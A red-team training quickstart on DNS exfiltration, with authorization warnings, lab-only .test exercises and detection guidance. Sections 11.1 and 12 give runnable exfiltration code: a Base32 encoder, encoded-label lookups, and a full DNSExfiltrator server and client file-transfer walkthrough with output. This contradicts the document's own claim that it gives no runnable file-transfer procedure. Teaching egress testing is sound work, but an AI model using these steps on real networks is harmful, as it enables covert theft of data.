---
id: EXT-003-STUDENT
title: EXT-003 DNS Exfiltration Student Quickstart
type: course-extension-student-quickstart
status: in-review
version: "0.9.0"
owner: TCOD
audience: [student]
export: include
last_reviewed: 2026-08-14
tags: [course-extension, dns, dns-exfiltration, egress-testing, red-team, student]
extension: EXT-003-dns-exfil
delivery_required: false
student_self_study: true
student_export_depth: standalone
presentation_required: false
sensitivity: sensitive
student_execution_boundary: approved-course-scope
cadre_controlled_components: [relay-infrastructure, public-service-selection]
---
# EXT-003 — DNS Exfiltration Student Quickstart

> [!abstract] What this is
> DNS exfiltration is the abuse of DNS queries as a low-bandwidth outbound channel. In this extension, you learn the red-team concept, observe the DNS behavior, and practice only with lab-only `.test` names, approved systems, synthetic labels, and controlled logs.

> [!danger] Authorized use only
> Do not run DNS exfiltration techniques against any organization, network, resolver, registrar, cloud account, endpoint, domain, or dataset unless that activity is explicitly covered by written authorization and rules of engagement. This quickstart does not authorize external testing.

## 1. Why This Extension Exists

DNS is often allowed through environments where other outbound traffic is restricted. That makes DNS a high-value topic for red-team planning, egress testing, defensive validation, and incident-response discussion.

The goal of this extension is not to teach unsupervised data movement. The goal is to help you understand:

- why authoritative DNS infrastructure can observe delegated subdomain lookups;
- how DNS query names can become a data-bearing channel;
- why public DNS testing requires strict authorization;
- how to safely reproduce the observable behavior inside a local `.test` lab;
- why encoding, chunking, caching, and resolver behavior matter; and
- how to document scope, telemetry, and cleanup.

> [!info] Red-team learning objective
> The important red-team lesson is not that DNS can move data. The important lesson is that egress testing requires written authorization, carefully controlled test data, understood routing, and defensible evidence handling.

## 2. Concept Overview

DNS turns names into resource records. A client usually asks a recursive resolver for a name. If the resolver does not already have an answer, it follows the DNS hierarchy until it reaches the authoritative source for that domain.

DNS exfiltration abuses the **query name** itself. If an operator controls the authoritative name server for a domain, lookups for subdomains under that domain can appear in authoritative DNS logs. A query label can therefore become a very low-bandwidth outbound channel.

Course-safe conceptual pattern:

```text
<SYNTHETIC-LABEL>.<APPROVED-LAB-ZONE>
```

Example lab-only pattern:

```text
student01-check.lab.training-dns.test
```

In this student workflow, you do not use public DNS. You use a lab-only zone such as `training-dns.test` and benign labels that identify the exercise action rather than carrying real data.

## 3. DNS Resolution Flow

### 3.1 Normal DNS Lookup

A normal DNS lookup is a resolution workflow. The client asks a resolver. The resolver either answers from cache or asks upstream DNS infrastructure until it reaches an authoritative source.

```mermaid
flowchart LR
    A[Student workstation] --> B[Recursive resolver]
    B --> C[Root / TLD DNS hierarchy]
    C --> D[Authoritative DNS server]
    D --> B
    B --> A
```

### 3.2 DNS Exfiltration Concept

In a DNS exfiltration scenario, the value of interest is embedded into a query label. The authoritative server does not need to receive a file over HTTP, SMB, SSH, or another common transfer channel. It only needs to receive the DNS lookup.

```mermaid
flowchart LR
    A[Approved lab host] --> B[Lab or enterprise resolver]
    B --> C[Authoritative DNS server for approved zone]
    C --> D[Query log]
    D --> E[Instructor review / evidence discussion]
```

The observable point is the authoritative DNS log. If the queried name is `student01-check.lab.training-dns.test`, that name can appear in the query log on the authoritative DNS server.

> [!warning] Encoding is not sanitization
> Encoding changes representation. It does not make sensitive data safe to move. Encoded secrets are still secrets.

## 4. Approved-Use Boundary

Your approved student workflow is limited to:

- instructor-assigned lab systems;
- lab-only `.test` DNS zones;
- instructor-approved DNS server addresses;
- benign synthetic labels;
- small manual DNS lookups;
- log review or instructor log confirmation;
- evidence capture; and
- cleanup.

Do not place any of the following into DNS labels, notes, screenshots, copied logs, or training files:

```text
real credentials
tokens
private keys
personal data
customer data
source code
production files
proprietary data
real employee identifiers
real client identifiers
```

> [!danger] Stop-work conditions
> Stop immediately and ask cadre for direction if you are unsure which DNS server is approved, whether a domain is public or lab-only, whether a value is synthetic, whether a resolver path leaves the lab, or whether the exercise has moved outside the assigned scope.

## 5. Student Placeholders

| Placeholder | Meaning |
|---|---|
| `<LAB_DNS_SERVER_IP>` | Instructor-approved lab DNS server address |
| `<APPROVED_LAB_ZONE>` | Lab-only DNS zone, for example `training-dns.test` |
| `<APPROVED_SYNTHETIC_LABEL>` | Benign synthetic label approved by cadre |
| `<APPROVED_STUDENT_SYSTEM>` | Student workstation assigned for this exercise |
| `<EVIDENCE_FILE>` | Course note or worksheet used for evidence capture |

The sanitized source also contains numbered placeholder blocks, such as `<PLACEHOLDER 1>`, `<PLACEHOLDER 2>`, and `<PLACEHOLDER 3>`, for examples that may be demonstrated by cadre. Do not replace those placeholders with your own executable workflow unless the instructor explicitly provides the approved lab values and tells you to run that portion.

## 6. Prerequisites

Before starting, confirm:

- the instructor has assigned EXT-003;
- your workstation is inside the approved lab network;
- you know the lab DNS server IP;
- you know the lab zone name;
- you know the allowed synthetic labels;
- public DNS is out of scope for your student workflow;
- you understand the stop-work conditions; and
- your evidence file is ready.

## 7. Required Tools

Linux systems normally use `dig` or `nslookup`:

```bash
dig -v
nslookup -version 2>/dev/null || true
```

Windows systems normally use `Resolve-DnsName` or `nslookup`:

```powershell
Resolve-DnsName -Name healthcheck.<APPROVED_LAB_ZONE> -Server <LAB_DNS_SERVER_IP>
nslookup healthcheck.<APPROVED_LAB_ZONE> <LAB_DNS_SERVER_IP>
```

If a command is missing, stop and ask the instructor for the approved alternative.

## 8. Real-World Track Awareness

The real-world track is included so you understand how DNS egress testing is planned in authorized red-team operations. It is not the default student execution path.

A real-world authorized DNS egress test may involve:

```text
registered training domain
authorized registrar account
cloud-hosted authoritative DNS server
custom nameserver such as ns.<approved-training-domain>
glue record pointing to an approved server IP
name-server delegation at the registrar
wildcard records for controlled subdomain handling
query logging on the authoritative server
synthetic-only test values
telemetry review and cleanup
```

### 8.1 Real-World Architecture Case Study

The conceptual real-world flow looks like this:

```mermaid
flowchart TB
    A[Approved source system] --> B[Organization recursive resolver]
    B --> C[Public DNS hierarchy]
    C --> D[Registrar delegation for approved domain]
    D --> E[Authorized authoritative DNS server]
    E --> F[Query log]
    F --> G[Red-team evidence review]
```

In this model, the red-team operator or course owner controls the authoritative DNS server for an approved domain. If a scoped source system causes a lookup for a subdomain under that approved domain, the query can reach the authoritative server and be logged.

Example conceptual naming pattern:

```text
Training domain:        <approved-training-domain>
Name server host:       ns.<approved-training-domain>
Authoritative DNS app:  BIND9 or equivalent
Query log path:         /var/log/named/query.log
Web presence:           https://<approved-training-domain>/
```

> [!warning] Public DNS boundary
> Public DNS can involve registrars, resolvers, cloud providers, recursive caches, reputation services, and logs outside the lab. Do not experiment with public DNS for this extension. Public DNS testing is a cadre-controlled and authorization-dependent activity.

### 8.2 Why Domain Preparation Matters

In authorized red-team planning, a domain used for DNS testing should be owned, documented, approved, and controlled by the course provider or assessment organization. The rules of engagement should identify the domain, registrar account owner, name-server configuration, logging location, retention requirement, test window, and teardown process.

A basic web presence may exist for the domain so that it is properly owned and operational. This is an infrastructure-readiness measure, not permission to disguise unauthorized activity.

> [!note] Red-team context
> Domain age, categorization, and reputation can affect how DNS activity is perceived in monitored environments. Treat this as an engagement-planning and OPSEC discussion topic. Do not treat it as permission to bypass controls or operate outside the rules of engagement.

### 8.3 What Stays Cadre-Controlled

The following real-world steps are awareness-only for students unless the instructor explicitly converts them into a controlled demonstration:

- registering or modifying a public domain;
- creating registrar glue records;
- delegating public name servers;
- exposing authoritative DNS services on the Internet;
- configuring wildcard records for a public domain;
- running tool-assisted DNS transfer workflows;
- reconstructing files from DNS fragments; and
- changing public DNS infrastructure or cloud firewall policy.

## 9. Local `.test` Lab Model

The default lab model is local-only:

```text
Lab zone:               training-dns.test
Authoritative DNS:      dns1.training-dns.test
Student workstation:    student01.training-dns.test
Lab network:            10.10.50.0/24
DNS server IP:          10.10.50.10
Synthetic namespace:    lab.training-dns.test
```

The `.test` track avoids public domain registration, registrar glue records, name-server delegation, cloud DNS receivers, and unintended interaction with third-party infrastructure.

```mermaid
flowchart LR
    A[Student workstation] -->|explicit query to lab DNS| B[10.10.50.10 dns1.training-dns.test]
    B --> C[training-dns.test zone]
    B --> D[/var/log/named/query.log]
    D --> E[Instructor confirmation]
```

> [!info] Why `.test`
> The `.test` namespace is used here as a lab-only convention. The operational control objective is to keep student activity inside the approved course range and avoid public DNS dependencies.

## 10. Step-by-Step Student Workflow

### Step 1 — Confirm the Exercise Boundary

Record the assigned values before running any DNS query:

```text
Extension: EXT-003-dns-exfil
Student system: <APPROVED_STUDENT_SYSTEM>
Lab DNS server: <LAB_DNS_SERVER_IP>
Lab zone: <APPROVED_LAB_ZONE>
Approved synthetic labels:
Instructor approval/time window:
```

Do not continue if any value is unknown.

### Step 2 — Confirm the DNS Healthcheck

Linux:

```bash
dig @<LAB_DNS_SERVER_IP> healthcheck.<APPROVED_LAB_ZONE>
```

Windows PowerShell:

```powershell
Resolve-DnsName healthcheck.<APPROVED_LAB_ZONE> -Server <LAB_DNS_SERVER_IP>
```

Alternative Windows syntax:

```powershell
nslookup healthcheck.<APPROVED_LAB_ZONE> <LAB_DNS_SERVER_IP>
```

Expected result: the query returns the instructor-defined lab answer. Record the command, timestamp, DNS server, and result.

### Step 3 — Select a Benign Synthetic Label

Use a label that identifies the lab action rather than carrying data.

Allowed examples:

```text
student01-check.lab.training-dns.test
range-smoke-test.lab.training-dns.test
module-dns-demo.lab.training-dns.test
healthcheck.training-dns.test
```

Not allowed:

```text
names
phone numbers
password-like strings
hashes from real systems
API tokens
internal hostnames outside the assigned range
client or organization names
```

### Step 4 — Perform a Manual DNS Lookup

Linux:

```bash
dig @<LAB_DNS_SERVER_IP> <APPROVED_SYNTHETIC_LABEL>.<APPROVED_LAB_ZONE>
```

Windows PowerShell:

```powershell
Resolve-DnsName <APPROVED_SYNTHETIC_LABEL>.<APPROVED_LAB_ZONE> -Server <LAB_DNS_SERVER_IP>
```

Alternative Windows syntax:

```powershell
nslookup <APPROVED_SYNTHETIC_LABEL>.<APPROVED_LAB_ZONE> <LAB_DNS_SERVER_IP>
```

Expected result: the query completes or returns a controlled lab answer. The core learning point is that the queried name is visible at the authoritative DNS logging point.

### Step 5 — Confirm Log Visibility

If the instructor grants log-view access, observe only the approved log. Otherwise, ask the instructor to confirm the query appeared.

Instructor-side log pattern:

```text
client <LAB_RESOLVER_OR_CLIENT_IP>#<SOURCE_PORT>: query: <APPROVED_SYNTHETIC_LABEL>.<APPROVED_LAB_ZONE> IN A
```

Student evidence:

```text
Date/time:
Student system:
DNS server:
Query name:
Observed result:
Instructor confirmation:
Notes:
```

### Step 6 — Repeat with One Additional Approved Label

Run one additional query only if instructed. Use a different benign label to observe that each query name appears separately in the log.

Example labels:

```text
student01-second-check.lab.training-dns.test
student01-wrapup.lab.training-dns.test
```

> [!warning] Noise discipline
> Do not generate loops, repeated high-volume queries, or randomized labels. Volume is part of the telemetry discussion, not a student execution requirement.

## 11. Encoding and Chunking Concept

Arbitrary strings may contain characters that are not valid in DNS labels. Encoding converts data into a restricted alphabet that can fit into DNS names.

Conceptual flow:

```text
synthetic input -> DNS-safe representation -> label-sized chunks -> DNS queries -> authoritative logs -> decode/reconstruct in a controlled discussion
```

Base32 is discussed because it uses DNS-compatible characters and is case-insensitive. Chunking is discussed because DNS labels and full DNS names have length limits.

```mermaid
flowchart LR
    A[Synthetic value] --> B[DNS-safe encoding]
    B --> C[Label-sized chunks]
    C --> D[DNS queries]
    D --> E[Authoritative logs]
    E --> F[Conceptual reconstruction]
```

### 11.1 Sanitized Encoding Demonstration Placeholders

PowerShell does not include a native Base32 encoder by default. For this technique, Base32 is useful because it converts data into characters that are safe to place inside DNS labels. In a course lab, this can be handled by defining a small helper function that takes an approved synthetic string and returns a DNS-safe encoded value.
```powershell
function ConvertTo-Base32 {
    param(
        [Parameter(Mandatory=$true, ValueFromPipeline=$true)]
        [string]$InputString
    )
    $bytes = [System.Text.Encoding]::UTF8.GetBytes($InputString)
    $alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567"
    $binaryString = -join ($bytes | ForEach-Object { 
        [Convert]::ToString($_, 2).PadLeft(8, '0') 
    })
    $chunks = [regex]::Matches($binaryString, '.{1,5}') | ForEach-Object {
        $_.Value.PadRight(5, '0').Substring(0,5)
    }
    $base32 = -join ($chunks | ForEach-Object { 
        $alphabet[[Convert]::ToInt32($_, 2)] 
    })
    return $base32
}
```

This example uses the helper function to encode approved synthetic test data and embed the resulting Base32 value into a DNS query.

```powershell
PS C:\WINDOWS\system32> function ConvertTo-Base32 {
>>     param(
>>         [Parameter(Mandatory=$true, ValueFromPipeline=$true)]
>>         [string]$InputString
>>     )
>>     $bytes = [System.Text.Encoding]::UTF8.GetBytes($InputString)
>>     $alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567"
>>     $binaryString = -join ($bytes | ForEach-Object {
>>         [Convert]::ToString($_, 2).PadLeft(8, '0')
>>     })
>>     $chunks = [regex]::Matches($binaryString, '.{1,5}') | ForEach-Object {
>>         $_.Value.PadRight(5, '0').Substring(0,5)
>>     }
>>     $base32 = -join ($chunks | ForEach-Object {
>>         $alphabet[[Convert]::ToInt32($_, 2)]
>>     })
>>     return $base32
>> }
PS C:\WINDOWS\system32> ConvertTo-Base32 'janedoe-3242128934'
NJQW4ZLEN5SS2MZSGQZDCMRYHEZTI

PS C:\WINDOWS\system32> nslookup NJQW4ZLEN5SS2MZSGQZDCMRYHEZTI.<authorized-domain>


Server:  <REDACTED>
Address:  <REDACTED>

Non-authoritative answer:
Name:    njqw4zlen5ss2mzsgqzdcmryhezti.<authorized-domain>
Address:  <REDACTED>
```

On the authoritative DNS server, the query appears in `query.log` with the Base32-encoded value embedded in the requested hostname. Because Base32 encoding is reversible, the original synthetic value can be recovered by decoding the captured label.

```bash
tail -f /var/log/named/query.log
```

```bash
14-May-2026 14:50:37.567 queries: info:
  client [LAB-RESOLVER-IP]#[SOURCE-PORT]:
  query: njqw4zlen5ss2mzsgqzdcmryhezti.<authorized-domain> IN A

14-May-2026 14:50:37.639 queries: info:
  client [LAB-RESOLVER-IP]#[SOURCE-PORT]:
  query: njqw4zlen5ss2mzsgqzdcmryhezti.<authorized-domain> IN A
```

The encoded DNS label can then be Base32-decoded to recover the original synthetic training value:

```bash
echo -n njqw4zlen5ss2mzsgqzdcmryhezti | tr '[:lower:]' '[:upper:]' | base32 -d
janedoe-3242128934
```

## 12. Tooling-Assisted Method Awareness

While manually embedding small values into DNS queries is straightforward, transferring larger datasets or files is considerably more complex. The data must first be encoded, divided into DNS-compatible chunks, and transmitted across multiple queries. On the receiving side, the individual chunks must be collected, reassembled in the correct order, and decoded to recover the original content. Rather than implementing this workflow manually, operators commonly use purpose-built tools that automate the encoding, chunking, transmission, and reconstruction process.

Understand the roles at a high level:

| Role | Conceptual purpose |
|---|---|
| Client-side component | Converts approved test content into DNS-compatible chunks and triggers DNS queries |
| Authoritative receiver | Observes query fragments and reconstructs approved test content |
| Shared configuration | Domain or lab zone, transfer identifier, and agreed parameters |
| Governance wrapper | Defines scope, data classification, logging, retention, and cleanup |

```mermaid
sequenceDiagram
    participant C as Approved client component
    participant R as Recursive resolver
    participant A as Authoritative receiver
    participant L as Controlled log/evidence
    C->>R: DNS query with synthetic fragment
    R->>A: Forward query under approved zone
    A->>L: Record observed query
    A-->>R: Controlled DNS response
    R-->>C: DNS response
```

> [!danger] No unsupervised DNS file transfer
> Do not attempt tooling-assisted DNS file transfer outside an instructor-directed, explicitly authorized lab. This quickstart intentionally does not provide a runnable procedure for moving files through DNS.

### 12.1 Server-Side Preparation

Before starting the DNSExfiltrator server, stop the existing BIND service so that DNSExfiltrator can bind directly to UDP/TCP port 53.

```bash
sudo systemctl stop named
```

Next, download the DNSExfiltrator project. This guide uses the maintained Python 3 fork by `rkbennett`.

```bash
git clone https://github.com/rkbennett/DNSExfiltrator
```

Create a dedicated Python virtual environment for the project. If the Python virtual environment package is not already installed, install it first.

```bash
sudo apt install python3-venv
```

Change into the project directory, create the virtual environment, and activate it.

```bash
cd DNSExfiltrator
python3 -m venv .venv
source .venv/bin/activate
```

Install the required Python dependencies.

```bash
pip install -r requirements.txt
```

Once the environment has been prepared, start the DNSExfiltrator server and specify the authorized domain and server password.

```bash
python3 dnsexfiltrator.py -d <authorized-domain> -p <password>
```

Example:

```text
(.venv)─(root㉿kali)-[~/DNSExfiltrator]
└─# python3 dnsexfiltrator.py -d <authorized-domain> -p <password>
[*] DNS server listening on port 53
```

The server is now listening for DNS queries directed to the configured authoritative domain. As encoded query fragments are received, the server collects them and prepares the transmitted data for reconstruction.

### 12.2 Client-Side Preparation from the Source Method

On the client system, where the approved training data resides, download the same DNSExfiltrator project used on the server. For Windows-based examples, the primary component is the `Invoke-DNSExfil.ps1` PowerShell script, although the complete repository may also be downloaded if required for the exercise.

During authorized engagements, the ability to execute PowerShell scripts like `Invoke-DNSExfil.ps1` depends on the target environment's security controls, execution policies, and organizational restrictions. This guide assumes the script is executed only within an isolated lab or an environment where its use has been explicitly authorized by the rules of engagement.

>[!info]
> In real-world operations, adversaries rarely rely on publicly available tooling exactly as released. Public scripts are often modified, reimplemented, or otherwise adapted to fit the operational environment, particularly when endpoint security products identify known tools. Likewise, authorized red-team operators may develop custom implementations or make engagement-specific modifications when permitted by the rules of engagement. Techniques for bypassing security controls, evading endpoint protection, or modifying tooling to avoid detection are outside the scope of this course and are not covered in this manual.

Before using the client component, dot-source the `Invoke-DNSExfil.ps1` script to make its functions available in the current PowerShell session.

```powershell
. .\Invoke-DNSExfil.ps1
```

For this demonstration, the client contains a benign training file that needs to be transferred using only DNS traffic. This scenario illustrates an environment where traditional outbound connectivity is unavailable or restricted, while DNS resolution remains functional.

The following example demonstrates the DNSExfiltrator workflow using an approved training file, an authorized domain, and a shared password.

```powershell
PS C:\Users\Administrator> DNSExfiltrator -filepath .\benign_file.txt `
>> -domainName <authorized-domain> `
>> -password <password> `
>> -useBase32

[*] Compressing (ZIP) the [.\benign_file.txt] file in memory
0

[*] Encrypting the ZIP file with password [<password>]
[*] Encoding the data with Base32
[*] Total size of data to be transmitted: [] bytes
[+] Maximum data exfiltrated per DNS request (chunk max size): [227] bytes
[+] Number of chunks: [2]
[*] Sending 'init' request

Name      : init.<BASE32-INITIALIZATION-DATA>.base32.<authorized-domain>
QueryType : TXT
TTL       : 0
Section   : Answer
Strings   : {OK}

OK

[*] Sending data...

<BASE32-ENCODED-DATA-CHUNK-1>
<BASE32-ENCODED-DATA-CHUNK-2>

[*] DONE!
```
### 12.3 File Receipt and Reconstruction

On the server side, DNSExfiltrator receives the initialization request, identifies that Base32 encoding is being used, collects the transmitted chunks, and writes the reconstructed ZIP archive to disk.

```bash
[*] DNS server listening on port 53
QNAME: init.<BASE32-INITIALIZATION-DATA>.base32.<authorized-domain>.
[+] Data was encoded using Base32
[+] Receiving file [b'benign_file.txt'] as a ZIP file in [2] chunks

QNAME: 0.<BASE32-ENCODED-DATA-CHUNK-1>.<authorized-domain>.
QNAME: 1.<BASE32-ENCODED-DATA-CHUNK-2>.<authorized-domain>.

[============================================================] 100.0%    Receiving file

[+] Decrypting using password [<password>] and saving to output file [b'benign_file.txt.zip']
[+] Output file [b'benign_file.txt.zip'] saved successfully
```

Finally, verify that the reconstructed archive has been received successfully, extract its contents, and confirm that the recovered file matches the original approved training file.

```bash
(.venv)─(kali㉿kali)-[~/DNSExfiltrator]
└─# ls *.zip
benign_file.txt.zip

(.venv)─(kali㉿kali)-[~/DNSExfiltrator]
└─# unzip benign_file.txt.zip

Archive:  benign_file.txt.zip
  inflating: benign_file.txt

(.venv)─(kali㉿kali)-[~/DNSExfiltrator]
└─# cat benign_file.txt

This is a benign training file used for the DNS exfiltration lab.

The purpose of this file is to demonstrate:
- Base32 encoding
- DNS query chunking
- Server-side reconstruction

Lab ID: DNS-EXFIL-001
Status: Training Data Only
```

### 12.4 Method Limits

Tooling-assisted DNS transfer is still constrained by DNS behavior and operational telemetry:

- It is low bandwidth compared with normal file-transfer channels.
- Large transfers require many DNS queries.
- Query length, label length, and resolver behavior constrain reliability.
- Internal resolvers, egress controls, DNS proxies, DoH policy, or filtering may interrupt the path.
- Endpoint scripting controls may prevent the client component from running.
- The generated query pattern may be visible in recursive resolver logs, authoritative logs, endpoint telemetry, and network sensors.


## 13. Telemetry and Detection Discussion

DNS exfiltration methods can create artifacts at multiple points:

- workstation shell history or script-block logging;
- endpoint process creation telemetry;
- DNS client cache;
- local resolver logs;
- recursive resolver logs;
- authoritative DNS logs;
- network packet metadata;
- firewall or DNS proxy logs;
- cloud provider logs;
- registrar change history; and
- BIND service logs.

High-signal patterns include:

```text
long labels
random-looking labels
many sequential queries
repeated queries to one domain
uncommon record types
high query volume
unexpected resolver path
newly seen domain or zone
```

> [!info] Defensive relevance
> Many detections are reactionary: they identify suspicious DNS behavior after the query has already been sent. That is why course exercises must use synthetic data and approved infrastructure only.

## 14. Method Constraints

DNS exfiltration is operationally constrained by:

- DNS label length;
- full DNS name length;
- allowed label characters;
- resolver caching;
- recursive resolver policy;
- endpoint DNS settings;
- DNS proxies and filtering platforms;
- DoH or forced resolver policy;
- UDP truncation and TCP fallback;
- rate limits and query volume; and
- monitoring coverage.

These constraints make DNS an unreliable and noisy bulk-transfer path. They also make it a useful learning case for red-team planning, egress control validation, and blue-team telemetry review.

## 15. Verification Steps

Your exercise is successful when:

- the healthcheck query works;
- the synthetic-label query reaches the approved DNS server;
- the query name is visible in the expected log or confirmed by cadre;
- your notes identify the DNS server, zone, timestamp, command, and result;
- no sensitive data appears in query labels;
- no public DNS infrastructure was used; and
- cleanup is complete.

## 16. Troubleshooting

### Issue: Healthcheck does not resolve

Check:

- the DNS server IP is correct;
- your system is on the assigned lab network;
- the lab DNS service is running;
- the lab zone name is correct;
- command syntax matches your operating system; and
- the instructor has opened the exercise window.

### Issue: Query does not appear in the log

Potential causes:

- the query was sent to the wrong DNS server;
- a local cache answered the query;
- the label or zone was mistyped;
- query logging is not enabled;
- timestamps differ between systems; or
- local resolver settings prevented the query from reaching the lab DNS server.

### Issue: `.test` behaves unexpectedly

Check:

- whether your host is using mDNS behavior for local names;
- whether the command explicitly specifies `<LAB_DNS_SERVER_IP>`;
- whether a VPN, proxy, DoH setting, or resolver override is active; and
- whether the lab DNS server is reachable from your subnet.

### Issue: You accidentally used the wrong domain or resolver

Stop immediately and notify cadre. Record what command was run, when it was run, and what domain or resolver was contacted. Do not delete evidence unless directed by the instructor. This is a scope-control event, not a troubleshooting exercise.

## 17. Cleanup Steps

After the exercise:

```text
Remove temporary synthetic-label notes that are not part of evidence.
Delete any test files created only for the exercise.
Return resolver settings to baseline if you changed them.
Confirm no public domains, public resolvers, or uncontrolled infrastructure were used.
Confirm evidence contains no sensitive data.
```

If the instructor asks you to capture evidence, retain only the approved evidence file and screenshots.

## 18. Evidence Expectations

Record only safe evidence:

```text
Extension: EXT-003-dns-exfil
Date/time:
Student system:
Lab DNS server:
Lab zone:
Synthetic query used:
Command used:
Observed result:
Instructor log confirmation:
Cleanup completed:
```

Do not include real secrets, credentials, tokens, private keys, personal data, or client data in screenshots, terminal logs, or notes.

## 19. Common Mistakes

- Using a real public domain instead of the assigned lab zone.
- Sending queries to a public resolver instead of the lab DNS server.
- Placing sensitive or realistic personal data in a query label.
- Running repeated lookups and creating unnecessary noise.
- Treating encoding as protection for sensitive data.
- Forgetting that DNS logs may persist after the exercise.
- Assuming the technique is authorized outside the course range.
- Confusing architecture awareness with permission to build public infrastructure.
- Copying cadre-only tooling examples into student notes.

## 20. Summary

DNS exfiltration works because DNS queries can carry operator-controlled labels to an authoritative DNS server. In this extension, you practice the observable DNS behavior safely with lab-only names, synthetic labels, approved systems, and controlled logs.

The real-world example is included as an architectural case study so you understand how an authorized DNS egress test may be planned. The student execution path remains the local `.test` workflow unless cadre explicitly authorizes a separate demonstration.

The key operational lesson is governance: technical capability does not create authorization. DNS egress testing must be scoped, logged, synthetic, and approved before any real-world use.
